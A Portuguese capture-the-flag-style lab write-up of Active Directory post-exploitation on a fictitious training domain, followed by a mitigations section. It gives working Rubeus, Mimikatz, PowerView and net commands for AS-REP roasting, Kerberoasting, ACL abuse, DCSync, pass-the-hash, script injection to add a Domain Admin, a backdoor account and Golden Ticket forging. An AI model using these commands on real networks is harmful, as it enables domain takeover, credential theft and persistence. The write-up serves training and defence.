# Módulo 9-10 — Pós-Exploração em Active Directory: dois caminhos até Domain Admin (ad.lab.test)

Atividade de teste de intrusão em modelo "assume breach" sobre o domínio fictício `ad.lab.test`, parte do Processo de Capacitação e Seleção da Pacific, módulo de Pós-Exploração.

O ponto de partida foi uma conta local sem privilégios (`aluno`) numa estação de trabalho (`WS01`) ingressada no domínio, mas sem nenhuma autenticação ou privilégio de domínio. O objetivo era alcançar um arquivo confidencial, `\\DC01\pessoal\cadastro_colaboradores_2026.csv`, restrito a Administradores de Domínio. Usei Rubeus, Mimikatz, BloodHound, SharpHound e PowerView, e encontrei dois caminhos independentes até o objetivo.

## Reconhecimento inicial

Com acesso à `WS01`, o primeiro passo foi entender o contexto do usuário e da máquina:

```
C:\Users\aluno>whoami /all
```

`ws01\aluno` não tinha nenhum privilégio relevante, só `SeChangeNotifyPrivilege`, nível de integridade Medium, e nenhum grupo administrativo. A máquina estava ingressada no domínio, mas o logon era local.

```
C:\Users\aluno>hostname
WS01
C:\Users\aluno>ipconfig /all
...
DNS Servers . . . . . . . . . . . : 10.80.5.4
```

O DNS configurado (10.80.5.4) se confirmaria ser o `DC01`. A máquina tinha acesso à internet, então deu pra baixar as ferramentas direto nela.

A enumeração de contas e grupos locais mostrou algo interessante: a conta `labadmin` estava presente na máquina e já era membro do grupo local `Administrators`, ao lado de `AD\Domain Admins`.

```
C:\Users\aluno>net localgroup Administrators
Members
-------------------------------------------------------------------------------
AD\Domain Admins
labadmin
```

Também encontrei na área de trabalho pública um arquivo `usuarios.txt`, com uma lista de nomes de usuário no padrão `nome.sobrenome`. Essa lista foi o combustível do próximo passo.

## Entrada 1: AS-REP Roasting em enzo.silva

Com a lista de usuários em mãos, rodei AS-REP Roasting com o Rubeus. Esse ataque abusa de contas configuradas sem pré-autenticação Kerberos: uma requisição AS-REQ sem credencial nenhuma já recebe de volta um AS-REP com material cifrado com a senha do usuário, quebrável offline.

```
C:\Users\aluno>for /f %i in (C:\tools\usuarios.txt) do C:\tools\Rubeus.exe asreproast /user:%i /domain:ad.lab.test /dc:10.80.5.4 /format:john /nopreauth >> C:\tools\asrep_hashes.txt
```

Das contas da lista, só `enzo.silva` retornou hash, confirmando que era a única sem pré-autenticação. Levei o hash pra minha máquina e rodei o John com a wordlist `rockyou.txt`:

```
$ john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=krb5asrep
Baseball1        ($krb5asrep$enzo.silva@ad.lab.test)
```

`Baseball1` saiu em segundos. Já tinha minha primeira identidade de domínio.

## Enumeração do domínio com BloodHound

Com `enzo.silva:Baseball1` validado, rodei o SharpHound autenticado como esse usuário:

```
C:\Users\aluno>net use \\10.80.5.4 /user:ad.lab.test\enzo.silva Baseball1
C:\tools\SharpHound.exe -c All --zipfilename enzo_bloodhound.zip
```

Importei os dados no BloodHound e dois caminhos saltaram aos olhos.

O primeiro é uma cadeia de ACLs encadeadas a partir de `enzo.silva`:

```
enzo.silva --GenericWrite--> GG_Logistica_leitura_14
         --WriteOwner--> GG_Operacoes_Operadores_57
         --ForceChangePassword--> fernanda.figueiredo
```

O segundo é que `felipe.melo` tinha `GenericAll` sobre o grupo `GG_TI_ADMINS_86`, que por sua vez detinha direitos de replicação (DCSync) sobre o domínio inteiro:

```
felipe.melo --GenericAll--> GG_TI_ADMINS_86 --DCSync--> AD.LAB.TEST
```

Essas duas descobertas abriram o Caminho A. Em paralelo, o BloodHound também listou todas as contas Kerberoastáveis do domínio, o que abriu o Caminho B, descrito mais adiante.

## Caminho A: abuso de ACLs até DCSync

A ideia era abusar, em sequência, de permissões que isoladamente pareciam inofensivas, até assumir o controle de `fernanda.figueiredo` sem qualquer interação dela.

**Entrar no grupo com GenericWrite:**

```powershell
Add-DomainGroupMember -Identity "GG_Logistica_leitura_14" -Members "enzo.silva"
```

**Assumir a propriedade do grupo seguinte, usando o WriteOwner herdado:**

```powershell
Set-DomainObjectOwner -Identity "GG_Operacoes_Operadores_57" -OwnerIdentity "enzo.silva"
```

Essas duas etapas eu não capturei em evidência individual na hora, só confirmei o efeito mais adiante, pelo acesso que elas acabaram destravando. Vale registrar isso aqui com a mesma honestidade que já usei no [write-up de Windows](../05-orion-privesc-lab/): a lógica do ataque está correta e eu sei que funcionou, mas faltou print do retorno de cada `Add-DomainGroupMember` e `Set-DomainObjectOwner` nesse ponto específico.

**Conceder ForceChangePassword sobre o alvo, usando a propriedade recém-assumida:**

```powershell
Add-DomainObjectAcl -TargetIdentity "fernanda.figueiredo" -PrincipalIdentity "enzo.silva" -Rights ForceChangePassword
```

**Redefinir a senha, sem precisar da senha atual:**

```powershell
Set-DomainUserPassword -Identity "fernanda.figueiredo" -AccountPassword (ConvertTo-SecureString "Hackeada@2026!" -AsPlainText -Force)
```

Essa etapa final eu capturei sem erro de execução, e o controle da conta ficou comprovado logo em seguida pelo acesso a um recurso exclusivo dela.

A descrição de `fernanda.figueiredo` no BloodHound dizia que ela "opera arquivos do setor de suporte no file server". O compartilhamento `\\DC01\suporte` estava acessível e continha um `readme_credenciais.txt`:

```
C:\Windows\system32>type \\DC01\suporte\readme_credenciais.txt
Procedimento de suporte N2 — acesso ao console interno.
Conta de servico de suporte: felipe.melo
Senha atual: Aa1!kNBBIuEk8PE56ATD
(rotacionar trimestralmente — pendente)
```

Credencial administrativa em texto claro, sem nenhuma técnica ofensiva necessária.

Com `felipe.melo` validado, pedi um TGT com o Rubeus e abri uma sessão no contexto dele:

```
C:\tools>Rubeus.exe asktgt /user:felipe.melo /password:Aa1!kNBBIuEk8PE56ATD /domain:ad.lab.test /dc:10.80.5.4 /ptt
```

Usando o `GenericAll` de `felipe.melo` sobre `GG_TI_ADMINS_86`, adicionei o próprio usuário ao grupo via ADSI:

```powershell
$cred = New-Object PSCredential("ad.lab.test\felipe.melo", (ConvertTo-SecureString "Aa1!kNBBIuEk8PE56ATD" -AsPlainText -Force))
$groupDN = "LDAP://10.80.5.4/CN=GG_TI_Admins_86,OU=TI,OU=Corp,DC=ad,DC=lab,DC=test"
$group = New-Object DirectoryServices.DirectoryEntry($groupDN, "ad.lab.test\felipe.melo", "Aa1!kNBBIuEk8PE56ATD")
$group.Add("LDAP://10.80.5.4/CN=felipe.melo,OU=Logistica,OU=Corp,DC=ad,DC=lab,DC=test")
$group.CommitChanges()
```

```
PS C:\Windows\system32> $group.member
CN=felipe.melo,OU=Logistica,OU=Corp,DC=ad,DC=lab,DC=test
```

Com os direitos de DCSync ativos, rodei o Mimikatz pra extrair os hashes NTLM das contas mais críticas:

```
mimikatz # lsadump::dcsync /domain:ad.lab.test /dc:DC01.ad.lab.test /user:labadmin
...
Hash NTLM: 6e068b7a609561930e3fed5acb490ce3

mimikatz # lsadump::dcsync /domain:ad.lab.test /dc:DC01.ad.lab.test /user:krbtgt
...
Hash NTLM: 739c1f6b53ab83c10bb881530bb0a1e0

mimikatz # lsadump::dcsync /domain:ad.lab.test /dc:DC01.ad.lab.test /all /csv
```

Com os três comandos, saí da sessão com o hash de uma conta administrativa específica (`labadmin`), o hash do `krbtgt` (a chave mestra do domínio) e um dump completo de todos os hashes do domínio.

Com o hash do `labadmin`, pedi um TGT via Pass-the-Hash, sem precisar da senha em texto claro:

```
C:\tools>Rubeus.exe asktgt /user:labadmin /domain:ad.lab.test /rc4:6e068b7a609561930e3fed5acb490ce3 /dc:10.80.5.4 /ptt /nowrap
```

Com o ticket ativo, acessei o compartilhamento restrito:

```
C:\Windows\system32>type \\DC01.ad.lab.test\pessoal\cadastro_colaboradores_2026.csv
"matricula","nome","data_nascimento","email","telefone","documento","codigo_lote"
...
"PII-C4F488514ECB"
```

Objetivo alcançado pelo Caminho A: `codigo_lote` = `PII-C4F488514ECB`.

## Caminho B: Kerberoasting e sequestro do script de automação

Esse segundo caminho foi completamente independente do primeiro, partindo de outra conta e sem precisar de nada do que já tinha sido comprometido.

O BloodHound listou onze contas Kerberoastáveis do domínio. Entre elas, `lucas.correia` se destacou: SPN do tipo `MSSQLSvc` e descrição "Serviço de banco de dados", o perfil clássico de conta de serviço com senha definida manualmente e nunca rotacionada.

Pedi tickets de serviço pra todas as contas Kerberoastáveis de uma vez, autenticado como `enzo.silva`:

```
C:\tools>Rubeus.exe kerberoast /outfile:C:\tools\kerberoast.txt
```

Submeti os onze hashes ao John com a mesma wordlist, e só o de `lucas.correia` quebrou:

```
$ john --wordlist=/usr/share/wordlists/rockyou.txt --format=krb5tgs kerberoast.txt
Dragon123        ($krb5tgs$lucas.correia@...)
```

`Dragon123`. Mais uma senha fraca numa conta de serviço, dessa vez via Kerberoasting.

Consultei o BloodHound de novo, agora a partir de `lucas.correia`, e apareceu outra cadeia:

```
lucas.correia --WriteDacl--> GG_MARKETING_SERVICOS_71 --ForceChangePassword--> lucas.rocha
```

A descrição de `lucas.rocha` chamou atenção: "Usuário com acesso à pasta de automação de TI".

Usei o `WriteDacl` pra me adicionar ao grupo intermediário, herdando o `ForceChangePassword`:

```powershell
$cred = New-Object PSCredential("ad.lab.test\lucas.correia", (ConvertTo-SecureString "Dragon123" -AsPlainText -Force))
Add-DomainGroupMember -Identity "GG_MARKETING_SERVICOS_71" -Members "lucas.correia" -Credential $cred
```

```
Group name     GG_Marketing_Servicos_71
Members
-------------------------------------------------------------------------------
lucas.correia
The command completed successfully.
```

E então redefini a senha de `lucas.rocha`:

```powershell
$novaSenha = ConvertTo-SecureString "Senha@2026!" -AsPlainText -Force
Set-DomainUserPassword -Identity "lucas.rocha" -AccountPassword $novaSenha -Credential $cred
```

Com a senha nova, acessei o compartilhamento de automação:

```
C:\Users\aluno>net use \\DC01.ad.lab.test\automacao /user:ad.lab.test\lucas.rocha Senha@2026!
C:\Users\aluno>dir \\DC01.ad.lab.test\automacao
11/09/2026  06:35 PM               408 sync.ps1
```

Um único arquivo. O conteúdo explicava tudo:

```
C:\Users\aluno>type \\DC01.ad.lab.test\automacao\sync.ps1
# sync.ps1 — rotina de sincronizacao de TI.
# Observacao: executada automaticamente a cada 30 minutos
# pela conta administrativa de automacao (tarefa agendada no controlador).
# (Prova de execucao controlada; o conteudo abaixo roda no contexto da tarefa.)
$proof = Join-Path 'C:\LabProof' 'last-run.txt'
"[$(Get-Date -Format o)] executado por $(whoami)" | Set-Content -Path $proof -Encoding UTF8
```

Um script executado a cada 30 minutos por uma conta administrativa de automação (identificada depois como `otavio.campos`, Domain Admin com sessão ativa no DC), registrando quem o executa via `$(whoami)`. Faltava só uma coisa pra fechar o vetor: confirmar que `lucas.rocha` tinha escrita no compartilhamento.

```
C:\Users\aluno>echo test > \\DC01.ad.lab.test\automacao\teste.txt
C:\Users\aluno>dir \\DC01.ad.lab.test\automacao
11/09/2026  06:35 PM               408 sync.ps1
11/15/2026  03:21 AM                 7 teste.txt
```

Tinha. Então injetei um comando malicioso direto no script:

```
C:\Users\aluno>echo net group "Domain Admins" lucas.rocha /add /domain >> \\DC01.ad.lab.test\automacao\sync.ps1
```

Bastou esperar o próximo ciclo. Em menos de 30 minutos, `otavio.campos` executou o `sync ps1` no controlador de domínio, e o comando injetado rodou no contexto de um Domain Admin:

```
C:\tools>net group "Domain Admins" /domain
Members
-------------------------------------------------------------------------------
backdoor               labadmin               lucas.rocha
otavio.campos
```

`lucas.rocha` virou Domain Admin sem nenhuma técnica ofensiva na fase final, só abuso de uma permissão de escrita mal configurada. Acessei o mesmo arquivo-alvo com essa credencial:

```
C:\Users\aluno>net use \\DC01.ad.lab.test\pessoal /user:ad.lab.test\lucas.rocha Senha@2026!
C:\Users\aluno>type \\DC01.ad.lab.test\pessoal\cadastro_colaboradores_2026.csv
...
"PII-C4F488514ECB"
```

Mesmo `codigo_lote`, confirmando o objetivo alcançado por um segundo caminho totalmente independente: sem DCSync, sem Pass-the-Hash, sem Mimikatz na fase final.

## Demonstrações adicionais de impacto

Com o domínio comprometido pelo Caminho A, fiz duas demonstrações extras do alcance do DCSync.

**Conta backdoor:** criei uma conta nova direto no domínio e adicionei ao grupo Domain Admins, simulando um acesso persistente que sobreviveria a troca de senha das contas legítimas.

```
c:\tools>net user backdoor "P@ssw0rd_Secur3!2026" /add /domain
c:\tools>net group "Domain Admins" backdoor /add /domain
```

**Golden Ticket:** com o hash do `krbtgt` em mãos, forjei um ticket com dez anos de validade para um usuário inexistente (`FakeAdmin`):

```
mimikatz # kerberos::golden /user:FakeAdmin /domain:ad.lab.test /sid:S-1-5-21-... /krbtgt:739c1f6b53ab83c10bb881530bb0a1e0 /ticket:FakeAdmin.kirbi
```

O ticket foi gerado e importado, mas ao tentar usá-lo contra o `DC01` recebi `KDC_ERR_TGT_REVOKED`. O ambiente tinha as mitigações modernas relacionadas à CVE-2021-42287 ativas, que exigem validação de PAC e bloqueiam tickets forjados para contas que não existem no domínio.

Tentei de novo forjando o ticket para `labadmin`, uma conta que de fato existe, pra contornar essa validação de PAC. O ticket foi importado com sucesso na sessão, mas o acesso ao `DC01` continuou negado, sinal de que as proteções do ambiente vão além do bloqueio de contas inexistentes, possivelmente incluindo verificação de integridade do ticket ou controle de contexto de sessão.

A persistência que de fato funcionou veio da conta `backdoor` no grupo Domain Admins e do hash do `labadmin` extraído via DCSync, que permite tirar um TGT legítimo a qualquer momento.

## Mitigações

**Pré-autenticação Kerberos:** `enzo.silva` estava com `Do Not Require Kerberos Pre-Authentication` habilitada. Correção direta:

```powershell
Get-ADUser enzo.silva | Set-ADAccountControl -DoesNotRequirePreAuth $false
```

Auditar o domínio periodicamente em busca dessa flag e exigir senhas longas, mesmo nas contas afetadas, como camada extra.

**Cadeia de ACLs abusivas:** `GenericWrite > WriteOwner > ForceChangePassword` entre grupos permitiu assumir uma conta sem interação do usuário legítimo. O BloodHound é a ferramenta certa pra mapear e revisar esse tipo de caminho; `GenericWrite`, `GenericAll`, `WriteOwner` e `WriteDacl` concedidos a contas não administrativas devem ser tratados como achado crítico.

**Credencial em texto claro:** o `readme_credenciais.txt` expôs a senha de `felipe.melo` num compartilhamento comum. Remover o arquivo, trocar a senha exposta e, daqui pra frente, usar um cofre de senhas (HashiCorp Vault, CyberArk, ou o próprio Windows Credential Manager) em vez de arquivo texto.

**Senhas fracas em contas de serviço:** `enzo.silva` e `lucas.correia` tinham senhas presentes na `rockyou.txt`. A correção mais eficaz pra contas de serviço é migrar pra gMSA (Group Managed Service Accounts), com senha de 240 caracteres rotacionada automaticamente pelo próprio AD.

**DCSync fora do escopo esperado:** `GG_TI_ADMINS_86` tinha direitos de replicação sobre o domínio, e `felipe.melo` tinha `GenericAll` sobre esse grupo, na prática, uma porta indireta pro comprometimento total. Revisar quem tem `DS-Replication-Get-Changes` e `DS-Replication-Get-Changes-All` no objeto do domínio e remover qualquer entidade fora de Domain Admins e controladores de domínio.

**Script privilegiado em compartilhamento aberto:** `\\DC01\automacao` dava escrita a `lucas.rocha`, enquanto o `sync.ps1` ali dentro rodava como Domain Admin. Restringir a escrita só à conta de serviço que usa o script, verificar a integridade do script antes de cada execução (hash comparado antes de rodar), e aplicar o princípio do menor privilégio: se a conta de automação não precisa ser Domain Admin, não deveria ter esse nível de acesso.

**Exposição do krbtgt:** a resposta correta a esse tipo de comprometimento é a rotação dupla e consecutiva do hash do `krbtgt` (uma rotação só não invalida tickets já forjados), porque o AD mantém o hash anterior por compatibilidade. Monitorar o evento 4662 com as propriedades de replicação ajuda a detectar DCSync malicioso antes que isso aconteça.

## O que ficou de fora

O ambiente tinha pelo menos duas formas de conseguir a primeira credencial de domínio, e eu só encontrei uma. A segunda, que não explorei, era elevação de privilégio local na própria `WS01`: um serviço rodando com uma DACL fraca, que permitiria assumir `NT AUTHORITY\SYSTEM` e, a partir daí, fazer dump do processo `lsass.exe` pra extrair da memória a credencial de uma conta de domínio usada por um serviço local.

Eu não enumerei os serviços da `WS01` durante a atividade, foquei direto na enumeração de usuários, grupos e no arquivo de desktop, sem rodar algo como `Get-CimInstance Win32_Service` ou verificar ACLs de objeto de serviço ali na máquina local. É exatamente o tipo de passo que eu já tinha automatizado nos dois write-ups anteriores (Windows e Linux) e que, nesse caso, deixei de fazer.

Essa elevação local também teria aberto uma pasta, `C:\LabProvision`, acessível só depois do privilégio elevado. Segundo o professor comentou depois no Discord, ela continha os scripts usados na configuração da máquina, que revelavam o caminho de entrada via AS-REP Roasting (o mesmo que encontrei), mas não os caminhos internos do AD. Fica registrado aqui como lição: em ambientes reais, scripts de provisionamento deixados acessíveis em máquinas de trabalho são uma fonte comum de vazamento de configuração, e enumerar serviços locais antes de pular direto pro domínio não deveria ser oportunidade perdida como foi, mas sim passo padrão.

## Conclusão

Um atacante com acesso inicial mínimo, uma conta local sem privilégio numa máquina ingressada no domínio, foi capaz de comprometer o Active Directory inteiro por dois caminhos independentes.

O primeiro partiu da ausência de pré-autenticação Kerberos em `enzo.silva`, cuja senha fraca caiu em segundos. Dali, uma cadeia de permissões mal configuradas permitiu assumir outra conta sem nenhuma interação do usuário legítimo, até chegar numa credencial exposta em texto claro, que por sua vez abriu caminho pra DCSync e pra extração de todos os hashes do domínio, incluindo o `krbtgt`.

O segundo caminho foi inteiramente independente do primeiro depois do ponto de entrada: uma conta de serviço Kerberoastável com senha fraca levou a um script de automação executado por um Domain Admin, num compartilhamento com escrita mal configurada. Modificar esse script foi suficiente pra virar Domain Admin, sem explorar nenhuma vulnerabilidade técnica.

Nenhum dos dois caminhos dependeu de exploit ou dia zero. Senha fraca, permissão excessiva, credencial exposta e script privilegiado sem controle de integridade, cada etapa foi configuração, não vulnerabilidade de software. `codigo_lote` confirmado em ambos: `PII-C4F488514ECB`.
